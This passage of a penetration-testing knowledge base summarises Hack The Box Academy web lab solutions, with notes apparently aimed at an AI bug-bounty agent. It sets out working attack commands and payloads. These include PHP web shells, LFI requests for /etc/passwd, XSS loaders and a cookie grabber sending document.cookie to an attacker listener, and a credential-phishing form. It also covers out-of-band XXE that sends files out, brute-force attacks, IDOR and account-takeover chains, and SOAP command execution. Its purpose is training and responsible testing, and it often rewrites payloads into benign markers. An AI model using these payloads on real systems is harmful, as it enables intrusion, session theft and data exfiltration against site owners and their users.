- WPScan Enumeration — plugin versions via `readme.txt` or `wpscan --enumerate --api-token` (photo-gallery 1.5.34)
- Exploiting a Vulnerable Plugin — Mail Masta LFI `count_of_send.php?pl=/etc/passwd`
- Attacking WordPress Users — `wpscan --password-attack xmlrpc` brute
- RCE via Theme Editor — admin → Appearance → Theme Editor → Twenty Seventeen `404 Template` → PHP shell → `/wp-content/themes/twentyseventeen/404.php?cmd=`
- Capstone — vhost blog.inlanefreight.local; version 5.1.6; theme twentynineteen; listable `/wp-content/uploads/`; non-admin user from wpscan; email-subscribers unauth file download (CSV export); Site Editor 1.1.1 LFI (`ajax_shortcode_pattern.php?ajax_path=`); brute erika → theme-editor shell
- Defense / MITRE T1190, T1078, T1505.003 / CWE-200, CWE-434, CWE-89 / detection (monitor wp-login.php + xmlrpc.php, `define('DISALLOW_FILE_EDIT', true);`, CI WPScan)
### Techniques, checks & commands
- Directory listing sweep: request every `wp-content/plugins/<slug>/`, `.../inc/`, `wp-content/uploads/` — "Index of" listing = CWE-548 finding; uploads listing often exposes private files.
- Users: `curl http://<h>/wp-json/wp/v2/users | jq` (id, name, slug); also wpscan `-e u` / author pages.
- XML-RPC method census: `curl -X POST http://<h>/xmlrpc.php -H "Content-Type: text/xml" --data '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' | grep '/string' | wc -l` — presence of `wp.getUsersBlogs` / `system.multicall` = brute-force amplifier; `pingback.ping` = SSRF lead.
- Plugin version without API: `/wp-content/plugins/<slug>/readme.txt` ("Stable tag"/changelog).
- WPScan: `wpscan --url http://<h> --enumerate --api-token <key> > output.txt` then grep plugins/themes/users; token from wpscan.com (free tier).
- Brute via XML-RPC (lab; BB only against own account to prove no lockout): `wpscan --password-attack xmlrpc -t 20 -U roger -P rockyou.txt --url http://<h>`.
- Mail Masta LFI (unauth): `/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd`.
- Site Editor 1.1.1 LFI (unauth): `/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/passwd`.
- Email Subscribers (email-subscribers) unauth file download — public PoC exports subscriber CSV without auth (BB: one redacted row then stop).
- Theme-editor RCE (needs admin; lab): insert `system($_GET['cmd']);` into 404 template, call `/wp-content/themes/twentyseventeen/404.php?cmd=id`. BB-safe: echo a unique marker; prefer an inactive theme; revert the edit. Absent when `DISALLOW_FILE_EDIT` is true.
- Multiple vhosts: map apex and `blog.` in /etc/hosts — WP may only answer on the vhost.
### Maps to
- methodology/cards/tech/wordpress.md, methodology/cards/vuln/file-inclusion.md, methodology/cards/recon/fuzzing.md; skills `tech-cms-apps`, `file-inclusion`, `web-fuzzing`

## HTB Labs: Part 28 - Cross-Site Scripting (XSS) - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-28-cross-site-scripting-xss/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-28-cross-site-scripting-xss.md
relevance: web-bb-core (stored/reflected/DOM/blind XSS; lab PoCs use alert + cookie theft — re-expressed below as benign markers)
### Topics (complete)
- Key takeaways — Reflected vs Stored vs DOM; payloads for cookie theft / keylogging / forged admin requests; filter evasion (mixed case, event handlers, encodings); cookie-exfil listener; defenses CSP / contextual encoding / HttpOnly
- Stored XSS (to-do app) — task text persisted and rendered → `<script>` executes for every viewer
- Reflected XSS — error message "Task '<input>' could not be added." reflects the input unencoded
- DOM XSS — task rendered client-side via innerHTML-style sink: `<script>` won't run, `<img src="" onerror=...>` does
- XSS Discovery — intercept registration in Burp to list params (fullname, username, password, email), automate with XSStrike → `email` is reflected-vulnerable
- Phishing — `/phishing` Image-URL param injected via `document.write` to plant a fake login form posting to attacker; `/phishing/send.php` delivers link to victim
- Session Hijacking (blind XSS) — registration fields not reflected to attacker → per-field remote-script loaders; vulnerable field = "Profile Picture URL"; cookie grabber `index.js` + PHP logger served by `php -S`
- Capstone — blog comment form; vulnerable "Website" field; stored blind payload fires in admin view
- Defense / MITRE T1189, T1059.007, T1539 / CWE-79 / detection (CSP `script-src 'self'` + nonces, no `unsafe-inline`/`unsafe-eval`; HttpOnly; contextual output encoding HTML/JS/attr/CSS)
### Techniques, checks & commands
- Context payloads (BB form — swap the lab's cookie theft for a benign marker; while Claude drives the browser use `console.log`, an `alert(document.domain)` PoC is fine in the report — SYSTEM-PROMPT §7):
  - HTML body: `<script>console.log('xss-<id>')</script>`
  - innerHTML/DOM sink (script tags inert): `<img src="" onerror="console.log('xss-<id>')">`
  - Break out of single-quoted attribute: `'><script ...></script>`; double-quoted: `"><script ...></script>`
  - URL/`href`/src field: `javascript:eval('var a=document.createElement(\'script\');a.src=\'//<oast>/<field>\';document.body.appendChild(a)')`
  - XHR-eval loader: `<script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "//<oast>/<field>");a.send();</script>`
  - jQuery present: `<script>$.getScript("//<oast>/<field>")</script>`
  - External script: `<script src="//<oast>/<field>"></script>`
- Reflected-in-error-message pattern: input echoed inside an app error string ("could not be added") — test error/validation messages, not only success views.
- Discovery: capture the form submit, enumerate every param, run `python xsstrike.py -u "http://<h>/?fullname=a&username=b&password=c&email=d@e.f"` (install: `git clone https://github.com/s0md3v/XSStrike.git; cd XSStrike; pip install -r requirements.txt`); confirm manually.
- Blind XSS field attribution: when input renders only in someone else's (admin) view, inject the loader set into one field at a time and tag the callback path with the field name (`//<oast>/profile_pic_url`) so the hit identifies the vulnerable field; listener `nc -lnvp 8081` or own OAST. Typical blind sinks: profile picture URL, comment "Website" field.
- Proof ceiling (BB): the remote-script fetch from the admin context is the execution oracle; the loaded JS logs/beacons a marker only — never `document.cookie`. Lab grabber (reference only): `new Image().src='http://<ip>:8081/index.php?c='+document.cookie` + PHP logger appending to cookies.txt, served by `sudo php -S 0.0.0.0:8081`; then cookie set in browser storage to hijack. Report HttpOnly absence as the impact enabler instead of stealing.
- Phishing via XSS (reference only — real-user credential harvest is off-floor): `document.write('<h3>Please login to continue</h3><form action=http://<ip>:8081><input type="username" name="username"><input type="password" name="password"><input type="submit" value="Login"></form>');` URL-encoded into `?url=`; often paired with removing the original form (`document.getElementById(...).remove()`). BB-safe proof = injected inert HTML marker element showing layout control.
- Firefox note: "First Party Isolation" can block manual cookie insertion when replaying a session.
### Maps to
- methodology/cards/vuln/xss-cross-site-scripting.md, methodology/cards/vuln/dom-xss.md, methodology/cards/vuln/xss-information-exfiltration-payload.md, methodology/cards/vuln/content-security-policy-csp-bypass.md, methodology/cards/vuln/hacking-with-cookies.md; skills `xss`, `csp-bypass`, `cookie-security`

## HTB Labs: Part 29 - File Upload Attacks - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-29-file-upload-attacks/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-29-file-upload-attacks.md
relevance: web-bb-core (layered upload-filter bypass ladder + SVG XXE source read)
### Topics (complete)
- Key takeaways — validation layers: client JS, server extension, MIME (Content-Type), magic bytes; alt extensions `.phtml .php5 .phar .pht`, case, double `.php.jpg`; `Content-Type: image/jpeg` + `GIF89a;` prefix; EXIF polyglots surviving processing; traversal in filename (`../../shell.php`)
- Absent Validation — upload `.php` shell, locate storage via download link (`/uploads/`), execute `hostname`
- Upload Exploitation — same shell reads /flag.txt
- Client-Side Validation — (1) delete the JS `if` check in DevTools; (2) upload a valid image through Burp, swap filename/content to the shell; storage `/profile_images/`
- Blacklist Filters — automate extension enumeration with web-extensions.txt (author's `automated_blacklist_checker.sh`, needs `dos2unix`) → `.phar` executes
- Whitelist Filters — generate `<ext>.png|.jpg|.jpeg|.gif` double-extension list → `.phar.png` / `.phtml.gif` pass both lists and execute
- Type Filters — Content-Type + MIME/magic checks: reverse order to `.png.phar`, prepend `GIF8` magic before PHP, keep Content-Type image
- Limited File Uploads — SVG-only logo upload → XXE `file:///flag.txt` renders in page source; `php://filter/convert.base64-encode/resource=upload.php` reads upload handler (uploads dir `./images/`)
- Capstone — contact-form image upload (`/contact/upload.php`, XML-ish body); SVG XXE dumps upload.php → learn storage `user_feedback_submissions/<YYMMDD>_<name>`, blacklist regex `.+\.ph(p|ps|tml)`, whitelist regex `^.+\.[a-z]{2,3}g$`, MIME vs Content-Type compare → `name.phar.png` with PNG header/footer kept + PHP appended → RCE
- Defense / MITRE T1190, T1505.003, T1059 / CWE-434 / detection (store outside webroot + download handler; allowlist + re-encode images; `noexec` mount, no script handlers)
### Techniques, checks & commands
- Ladder (stop at first rung that lands; BB proof = benign PHP echo of a unique marker, e.g. `<?php echo 'up-'.md5('id'); ?>`, not a `system()` shell):
  1. Raw `.php` → find storage path from the download/preview link or response (`/uploads/`, `/profile_images/`).
  2. Client-side only → bypass in DevTools (remove the validation `if`/`onchange` check or `accept=` attr) or upload a real image and swap `filename=` + body in the proxy.
  3. Blacklist → fuzz extension with `/usr/share/seclists/Discovery/Web-Content/web-extensions.txt` (Burp Intruder on the `filename` extension, Payload Encoding off); `.phar`, `.phtml`, `.pht`, `.php5`, `.php7`, `.phps` and case variants commonly slip through.
  4. Whitelist → double extension list: `while read -r EXT; do for i in png jpg jpeg gif; do echo "$EXT.$i"; done; done < web-extensions.txt > web-extensions-double.txt`; test both orders (`shell.phar.png` and `shell.png.phar`). Unanchored whitelist regex (no `$`) admits `shell.jpg.php`; anchored whitelist admits `shell.phar.png` which Apache may still execute if its handler matches `.phar` anywhere in the name.
  5. Content-Type / MIME → set part header `Content-Type: image/png|image/gif|image/jpeg`; prefix body with magic (`GIF8`/`GIF89a;`, or keep real PNG header `\x89PNG` + trailing `IEND` chunk and append PHP after image bytes).
- Read the regexes when source is obtainable: blacklist `.+\.ph(p|ps|tml)` blocks php/phps/phtml/php2-7 anywhere but misses `.phar`; whitelist `^.+\.[a-z]{2,3}g$` only checks the final suffix.
- Predictable storage names: handler built name as `date('ymd')_<original>` in `user_feedback_submissions/` → shell URL is computable even when the response never discloses it.
- SVG XXE in "limited" (image-only) uploads: replace SVG body with `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]><svg>&xxe;</svg>`; the entity value appears where the SVG is embedded (view page source/response, not the rendered image).
- Source disclosure via XXE: `<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php">` → base64 in page → decode to read validation logic and upload dir; base64 filter also handles relative paths and PHP that would otherwise break XML.
- Upload responses that echo base64 of the stored image indicate server-side processing — check whether the upload endpoint itself parses XML (request body XML) for direct XXE.
- Other limited-upload attacks named in takeaways: filename traversal (`filename="../../shell.php"`), EXIF-comment polyglot surviving re-encode.
### Maps to
- methodology/cards/vuln/file-upload.md, methodology/cards/vuln/xxe-xee-xml-external-entity.md, methodology/cards/vuln/svg-sanitizer-bypasses.md, methodology/cards/vuln/lfi2rce-via-php-filters.md; skills `file-upload`, `xxe`, `rce`

## HTB Labs: Part 30 - Web Attacks - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-30-web-attacks/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-30-web-attacks.md
relevance: web-bb-core (HTTP verb tampering, IDOR incl. encoded refs + chained IDOR→ATO, XXE in-band/CDATA/error/blind)
### Topics (complete)
- Key takeaways (as stated) — IDOR on numeric/GUID refs; CSRF forms; CL vs TE smuggling; parameter tampering of hidden fields/cookies/JSON; anti-CSRF tokens, SameSite, indirect reference maps (labs only cover verb tampering, IDOR, XXE)
- HTTP Verb Tampering (auth bypass) — `reset.php` behind HTTP Basic auth for GET; replaying as `OPTIONS` executes the reset unauthenticated
- Bypassing Security Filters — command-injection filter blocks `;` in GET param only; Burp "Change request method" to POST (moves params into body) bypasses filter → `file; cp /flag.txt ./`
- Mass IDOR Enumeration — `documents.php` POST `uid=` → Intruder 1..20 (response length outlier) or curl loop + grep `documents/.*\.(pdf|txt)` + wget
- Bypassing Encoded References — `download.php?contract=MQ%3D%3D` = urlencode(base64("1")); script `echo -n $i | base64 -w 0 | jq -sRr @uri` + `curl -s -O -J`; stored name `contract_<md5>.pdf` (md5 of the id)
- IDOR in Insecure APIs — profile PUT carries `uid`+`uuid` guard and `role=employee` cookie; DELETE says admin-only → set cookie `role=admin` on GET `/profile/api.php/profile/5` to read other users incl. uuid
- Chaining IDOR Vulnerabilities — loop GET 1..100 with `Cookie: role=admin`, grep `admin` → admin uid 10 + uuid; PUT admin profile with leaked uid/uuid to change email
- Local File Disclosure (XXE) — contact form XML body; email value reflected; internal entity test then `php://filter/convert.base64-encode/resource=connection.php` → api_key
- Advanced File Disclosure — CDATA wrapping via external DTD (`%begin;%file;%end;`) and error-based XXE on `/error` (path to file leaks in parser error)
- Blind Data Exfiltration — `/blind` OOB: external DTD defines `%oob` → `&content;` fetches `http://<ip>:8000/?content=%file;` (base64)
- Capstone — login → `/api.php/user/74` IDOR enumerates users (admin uid 52) → `/api.php/token/<uid>` leaks any user's reset token → `/reset.php` with victim uid+token, switched POST→GET → admin ATO → admin "Add Event" XML body → XXE php://filter `/flag.php`
- Defense / MITRE T1190, T1552, T1566 / CWE-352, CWE-639, CWE-918 / detection (anti-CSRF + SameSite Lax/Strict, indirect reference maps/GUIDs, WAF)
### Techniques, checks & commands
- Verb tampering for auth bypass: when a path returns 401/Basic-auth prompt on GET, replay with `OPTIONS`, `HEAD`, `POST`, `PUT`, `PATCH`, arbitrary verb; a 200/blank body plus a state change = auth limited to specific verbs (e.g. Apache `<Limit GET POST>`). BB: only against a no-op/reversible action on own data; never a destructive reset.
- Verb tampering for filter bypass: input filters that inspect `$_GET` only while the handler reads `$_REQUEST` — use Burp right-click → "Change request method" (it relocates params URL↔body; hand-editing GET→POST without moving params fails). Signal: "Malicious request denied!" on GET, accepted on POST.
- Command-injection proof after bypass (BB-safe): `file; id` / `file;echo marker-$(hostname)` rather than file copying.
- IDOR sweep: Intruder on `uid=§1§` with numeric list (`for i in {1..20}; do echo $i >> ids.txt; done`), sort by Length — outlier = extra object; scripted: `curl -s -X POST -d "uid=$i" $url/documents.php | grep -oP "documents\/.*?\.(pdf|txt)"`. BB: limit to own two accounts' ids.
- Encoded references: decode in Burp Decoder (URL → base64); regenerate: `contract=$(echo -n "$i" | base64 -w 0 | jq -sRr @uri)`; `curl -s -O -J "$url/download.php?contract=$contract"` (`-O -J` honors Content-Disposition name). Front-end JS often reveals the encoding (e.g. `CryptoJS.MD5(btoa(uid))`), so hashed filenames are computable too; `wc *.pdf` to spot non-empty.
- Role-in-cookie privilege: cookie `role=employee` sent to API → flip to `role=admin` on GET `/profile/api.php/profile/<id>` = read any profile; error text "Deleting employees is for admins only" reveals the role name.
- uuid-as-guard pattern: PUT requires matching `uuid`, but GET leaks it → chain read-IDOR (leak uuid) into write-IDOR (PUT other user's profile). BB: write only on own second account.
- Token-endpoint IDOR → ATO: `/api.php/token/<uid>` returns another user's password-reset token; `/reset.php` accepts `uid`+`token`+`password`; when POST is CSRF/ownership-checked, method-switch to GET may skip the check. BB: demonstrate on controlled victim account only.
- XXE in-band: confirm with internal entity `<!DOCTYPE email [<!ENTITY company "marker-123">]>` and `&company;` in a reflected element (email/name); then `<!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=connection.php">` (SYSTEM needed for external; base64 avoids `< > &` breaking XML).
- XXE CDATA wrap (non-PHP stacks / raw files with markup): host `xxe.dtd` = `<!ENTITY joined "%begin;%file;%end;">` via `python -m http.server 8000`; payload `<!DOCTYPE email [<!ENTITY % begin "<![CDATA["><!ENTITY % file SYSTEM "file:///flag.php"><!ENTITY % end "]]>"><!ENTITY % xxe SYSTEM "http://<ip>:8000/xxe.dtd">%xxe;]>` + `&joined;` (joining must happen in external DTD — internal subset forbids mixing internal/external param entities).
- Error-based XXE (no reflection but errors shown): first send an undefined entity to see if errors display; DTD: `<!ENTITY % file SYSTEM "file:///flag.php"><!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">`; payload `<!DOCTYPE email [<!ENTITY % remote SYSTEM "http://<ip>:8000/xxe.dtd">%remote;%error;]>` — file content appears in the error message (length-limited; may fail on special chars).
- Blind OOB XXE: DTD `<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/<file>.php"><!ENTITY % oob "<!ENTITY content SYSTEM 'http://<ip>:8000/?content=%file;'>">`; payload `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE email [<!ENTITY % remote SYSTEM "http://<ip>:8000/xxe.dtd">%remote;%oob;]><root>&content;</root>` → base64 arrives in listener query string. BB: read `/etc/hostname`, one file, then stop.
### Maps to
- methodology/cards/vuln/403-and-401-bypasses.md, methodology/cards/vuln/command-injection.md, methodology/cards/vuln/idor.md, methodology/cards/vuln/reset-password.md, methodology/cards/vuln/account-takeover.md, methodology/cards/vuln/xxe-xee-xml-external-entity.md, methodology/cards/vuln/csrf-cross-site-request-forgery.md, methodology/cards/vuln/http-request-smuggling.md (named only); skills `api-misconfig` (verb tampering), `idor`, `xxe`, `ato`, `command-injection`

## HTB Labs: Part 31 - Session Security - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-31-session-security/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-31-session-security.md
relevance: web-bb-core (session identifiers, fixation, cookie flags, CSRF/XSS chaining, open-redirect token leak) — mostly conceptual quiz + one stored-XSS→admin-session capstone
### Topics (complete)
- Key takeaways — session lifecycle (create/maintain/timeout/server-side invalidation); cookie attrs HttpOnly / Secure / SameSite; session fixation (pre-auth id kept post-login); token entropy via Burp Sequencer; hijack vectors (sniffing, XSS, log exposure)
- Session identifier type — `auth-session` cookie inspected in DevTools → Storage (options: URL parameter, URL argument, body argument, cookie, proprietary)
- Session Fixation — HttpOnly does NOT prevent fixation (it only blocks script reads)
- Obtaining Session Identifiers without User Interaction — internal attacker on VPN can sniff cleartext-HTTP cookies
- Cross-Site Scripting — TLS stops sniffing, not XSS cookie theft
- CSRF — GET-based state change with no anti-CSRF still exploitable; TLS doesn't stop CSRF
- CSRF (POST-based) — Secure cookie flag doesn't stop leaking a victim's CSRF token (e.g. via injection on the page)
- XSS & CSRF Chaining — SOP does not block a same-origin XSS from driving state changes (profile visibility toggle)
- Exploiting Weak CSRF Tokens — malicious page used a user-triggered `onclick` handler to evade popup blockers
- Open Redirect — token-bearing redirect (complete.html) leaks token to attacker even if the endpoint were GET-based
- Capstone — stored XSS in profile "Country" field; filter-evading `<video>` animation-event payload; admin-visit emulator `/submit-solution?url=<profile>`; stolen admin `auth-session` set in DevTools → make admin profile public → download PCAP → Wireshark `frame contains "FLAG"` finds token in HTTP param
- Defense / MITRE T1539, T1550.004, T1078 / CWE-384, CWE-613, CWE-614 / detection (rotate session id at login, Secure+HttpOnly+SameSite, idle + absolute timeouts, server-side revoke on logout)
### Techniques, checks & commands
- Identify the session carrier (cookie vs URL/body param) and its flags in DevTools Storage; URL-carried session ids leak via Referer/logs.
- Session fixation test (own accounts): note pre-login cookie value → log in → if the same value is still the session = fixation; independent of HttpOnly. Then check whether the app accepts an attacker-supplied id (URL param/cookie injection).
- Logout/expiry test: replay old `auth-session` after logout and after idle timeout — still valid = CWE-613.
- Entropy: Burp Sequencer on the Set-Cookie token (capture live, ≥ several thousand samples) to spot predictable generators.
- CSRF reasoning rules: TLS and Secure flag are irrelevant to CSRF; GET state changes without token are CSRF-able; SameSite + unpredictable per-session token are the real controls; same-origin XSS defeats all CSRF defences (read token from DOM, then submit).
- Popup-blocker evasion in CSRF PoCs: trigger `window.open`/navigation from an `onclick` (user gesture) on the attacker page.
- Open-redirect token leak: if a flow appends a token to a redirect target the attacker controls, the token arrives at the attacker host via the redirect URL/Referer regardless of HTTP verb.
- Event-handler XSS that passes tag/handler blocklists (benign form): `<style>@keyframes x{}</style><video style="animation-name:x" onanimationend="console.log('xss-<id>')"></video>` — fires without user interaction. Lab version navigated to `http://<ip>:4444/index.php?c='+document.cookie` (reference only; BB proof = marker + note HttpOnly absent).
- Admin-bot vectors: an endpoint that makes a privileged bot visit a URL (`/submit-solution?url=`) turns stored XSS into admin-context execution — in BB, report the reachable privileged context, don't take the session.
- PCAP triage: Wireshark display filter `frame contains "FLAG"` (generalise: `frame contains "token"`, `http.request.uri contains "token"`) to find secrets in captured HTTP.
### Maps to
- methodology/cards/vuln/hacking-with-cookies.md, methodology/cards/vuln/csrf-cross-site-request-forgery.md, methodology/cards/vuln/xss-cross-site-scripting.md, methodology/cards/vuln/open-redirect.md, methodology/cards/vuln/account-takeover.md; skills `cookie-security`, `csrf`, `xss`, `open-redirect`, `ato`

## HTB Labs: Part 38 - Web Fuzzing - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-38-web-fuzzing/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-38-web-fuzzing.md
relevance: web-bb-core (ffuf/gobuster dir, recursion, param values, vhost/DNS, finding validation, API endpoint fuzzing)
### Topics (complete)
- Key takeaways — fuzz every request part (path, params, headers, body); ffuf + wfuzz with tuned concurrency; recursion; filter calibration `-fs -fc -fl -fw`; framework-matched SecLists wordlists
- Directory and File Fuzzing — `directory-list-2.3-medium.txt` with default-size filter, then `common.txt` + `-e .php,.html,.txt,.bak,.js` inside each found dir (flag dir → flag.html)
- Recursive Fuzzing — `-recursion -ic -e .html` reaches `level1/level2/level3/threatcon_level2/`
- Parameter and Value Fuzzing — GET `get.php?x=FUZZ` with `-mc all -fc 404`; POST `-d "y=FUZZ"` + urlencoded Content-Type; confirm with curl
- Virtual Host and Subdomain Fuzzing — `gobuster vhost --append-domain`; `gobuster dns -d`
- Filtering Fuzzing Output — repeat POST fuzz with verbose output to read size/words/lines and choose filters
- Validating Findings — a fuzz hit (hidden dir with tar.gz backup) is validated responsibly by inspecting headers (Content-Length) rather than downloading/extracting sensitive data
- API Fuzzing — `webfuzz_api` (PandaSt0rm) endpoint brute → `/czcmdcvt`
- Capstone — dir fuzz → `/admin/panel.php` "Invalid parameter" → value fuzz `accessID=getaccess` → hint vhost `fuzzing_fun.htb` → gobuster vhost → `hidden.fuzzing_fun.htb` → manual-depth recursion `/godeep/stoneedge/bbclone/type3`
- Defense / MITRE T1595.002, T1083 / CWE-200, CWE-548 / detection (gateway rate limits, 404/403/500 spike alerts, uniform 404 for non-existent paths)
### Techniques, checks & commands
- Baseline dir fuzz: `ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -u http://<h>/FUZZ -fs 82 -s` (82 = catch-all response size seen on first run).
- Files inside a dir: `ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://<h>/<dir>/FUZZ -e .php,.html,.txt,.bak,.js -v -s` (`-e` appends each extension to every word; also tries the bare word → finds both dirs and files). Don't hard-code `FUZZ.html` — it hides extensionless dirs.
- Recursion: `ffuf -w directory-list-2.3-medium.txt -ic -v -u http://<h>/recursive_fuzz/FUZZ -e .html -recursion -s` — `-ic` ignores wordlist comment lines (the directory-list files start with `#` headers); add `-recursion-depth N` to bound it. When recursion misses (non-200 dir responses), walk levels manually one ffuf per discovered dir.
- GET value fuzz: `ffuf -w common.txt -u "http://<h>/get.php?x=FUZZ" -mc all -fc 404 -s` (`-mc all` + exclude only 404 catches 200/302/500 oddities).
- POST value fuzz: `ffuf -u http://<h>/post.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "y=FUZZ" -w common.txt -mc 200 -v -s`; replay hit with `curl -X POST ... -d "y=SUNWmc"`.
- Error message as oracle: "Invalid parameter" on a bare page signals an expected param — fuzz names, then values (`panel.php?accessID=FUZZ -fs 58`).
- VHosts with gobuster: map apex in /etc/hosts, `gobuster vhost -u http://inlanefreight.htb:<port> -w common.txt --append-domain` (without `--append-domain` gobuster sends bare words as Host); filter `| grep 'Status: 200'`.
- DNS subdomains: `gobuster dns -d inlanefreight.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt`.
- Filters reference: `-fs` size, `-fc` status, `-fw` words, `-fl` lines; matchers `-mc`, `-ms`, `-mw`, `-ml`; `-v` shows full URL + redirect; `-s` silent.
- Validating findings (Floor-aligned): for an exposed backup/archive, prove existence and size with `curl -I` (Content-Length) or a HEAD/Range request — don't download or extract a likely-sensitive archive; record the header as evidence.
- API endpoint fuzzing: `git clone https://github.com/PandaSt0rm/webfuzz_api.git; cd webfuzz_api; pip3 install -r requirements.txt; python3 api_fuzzer.py http://<h>:<port>` → curl each valid endpoint.
### Maps to
- methodology/cards/tech/pentesting-web.md, methodology/cards/tool/web-tool-wfuzz.md, methodology/cards/recon/external-recon-methodology.md, methodology/cards/vuln/web-api-pentesting.md; skills `web-fuzzing`, `web2-recon`, `subdomain`

## HTB Labs: Part 39 - Web Service & API Attacks - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-39-web-service-and-api-attacks/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-39-web-service-and-api-attacks.md
relevance: web-bb-core (WSDL/SOAP, SOAPAction spoofing, path-segment cmd injection, SQLi in SOAP, API path traversal, SSRF, XXE, ReDoS)
### Topics (complete)
- Key takeaways — WSDL discovery/parsing; SOAP envelope tampering; XXE file read / internal SSRF; command + SQL injection via REST and SOAP; defenses (gateways, schema validation, no external DTDs)
- Web Service & API Attacks (WSDL) — a WSDL `operation` ≈ a method; WSDL lists services, location, calling convention
- SOAPAction Spoofing — body of an allowed op (`LoginRequest`) sent with `SOAPAction: "ExecuteCommand"` executes `<cmd>uname -m</cmd>` → x86_64
- Command Injection — `/ping-server.php/system/<cmd>` path-segment exec (`ls`, `id` → root); arguments need URL encoding
- Information Disclosure (with a twist of SQLi) — `/?id=3` returns user records; `sqlmap ... --batch --dump -v 0` finds hidden row
- Arbitrary File Upload — anonymous upload accepts PHP `$_REQUEST['cmd']` shell → hostname
- Local File Inclusion — ffuf API brute with `common-api-endpoints-mazen160.txt` finds `/api/download`; traversal `..%2f..%2f..%2f..%2fetc%2fpasswd` in path segment
- Cross-Site Scripting — double-URL-encoded payload does not execute (single decode only)
- Server-Side Request Forgery — SSRF can reveal a local-only port (3002) on the server
- Regular Expression DoS — more than one payload length can trigger catastrophic backtracking
- XML External Entity Injection — `file://` scheme inside SYSTEM entity reads internal files
- Capstone — XML login form; SQLi delivered via SOAP `Login` op on `:3002/wsdl` (`?wsdl` shows username/password params) with `admin' or '1'='1`
- Defense / MITRE T1190, T1059 / CWE-611, CWE-918, CWE-89 / detection (disable external entities, gateway schema validation Kong/Apigee, mTLS between services)
### Techniques, checks & commands
- WSDL discovery: `/wsdl?wsdl` (also `?wsdl`, `?disco`, `.asmx?wsdl`); read `<operation>` names, message parts, and `soapAction` values.
- SOAPAction spoofing (python): `requests.post("http://<h>:3002/wsdl", data=<envelope with LoginRequest/cmd>, headers={"SOAPAction":'"ExecuteCommand"'})` — envelope `<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" ...><soap:Body><LoginRequest xmlns="http://tempuri.org/"><cmd>id</cmd></LoginRequest></soap:Body></soap:Envelope>`; result in `<result>`. Signal: restricted op runs while body names an allowed op (service dispatches on header).
- SQLi in SOAP: put `admin' or '1'='1` in the `<username>` element of the Login op with headers `SOAPAction: "Login"`, `Content-Type: text/xml; charset=utf-8`; app may hang/error on wrong syntax — iterate quoting. Front-end XML login forms often proxy to the SOAP service.
- Path-segment command exec: `curl http://<h>:3003/ping-server.php/system/id`; arguments must be URL-encoded (`ls%20-la`). BB proof: `id`/`hostname` once.
- SQLi on API id param: `sqlmap http://<h>:3003/?id=1 --batch -v 0` (lab used `--dump`; BB: stop at DBMS banner / one row, no dump).
- API endpoint brute: `ffuf -w common-api-endpoints-mazen160.txt -u 'http://<h>:3000/api/FUZZ' -s` → `/api/download` asks for a filename.
- Path traversal in REST path segment: encode slashes `..%2f..%2f..%2f..%2fetc%2fpasswd` so the router doesn't split the segment; prove with one benign file.
- Anonymous upload of PHP (`<?php if(isset($_REQUEST['cmd'])){ system($_REQUEST['cmd']); die; }?>` in lab) — BB proof = echo marker.
- XSS encoding note: payloads are decoded once — double-URL-encoding breaks a working reflected payload (useful to know when a WAF decodes twice vs app once).
- SSRF via API: point the fetch param at `http://127.0.0.1:<port>` to enumerate local-only services (timing/body differences); BB: a couple of ports, no sweep.
- ReDoS (reference only, floor: no availability impact): user-supplied input matched by a vulnerable regex; several input lengths trigger slowdown — report from a single short timing sample on own resource, never load.
- XXE: `<!ENTITY somename SYSTEM "file:///etc/hostname">` — SYSTEM takes a URL or URI scheme (`file://`).
### Maps to
- methodology/cards/vuln/web-api-pentesting.md, methodology/cards/vuln/dotnet-soap-wsdl-client-exploitation.md, methodology/cards/vuln/command-injection.md, methodology/cards/vuln/sql-injection.md, methodology/cards/tool/sqlmap.md, methodology/cards/vuln/file-inclusion.md, methodology/cards/vuln/file-upload.md, methodology/cards/vuln/ssrf-server-side-request-forgery.md, methodology/cards/vuln/regular-expression-denial-of-service-redos.md, methodology/cards/vuln/xxe-xee-xml-external-entity.md; skills `api-misconfig`, `sqli`, `command-injection`, `xxe`, `ssrf`

## Bucket summary (htb-web-b)
- posts covered: 12/12 (all read in full; image-only figures carry no text and were not recoverable — noted where a step's detail lived only in a screenshot, e.g. Part 31 quiz answers, Part 27 email-subscribers PoC, Part 29 Burp request bodies)
- new-card candidates:
  - tool/ffuf (or recon/web-content-discovery) — no card covers ffuf/gobuster content, extension, recursion, vhost, param/value fuzzing and filter calibration; `recon/fuzzing.md` is binary/coverage fuzzing and `tool/web-tool-wfuzz.md` is wfuzz-only (sources: Parts 26, 38, 1)
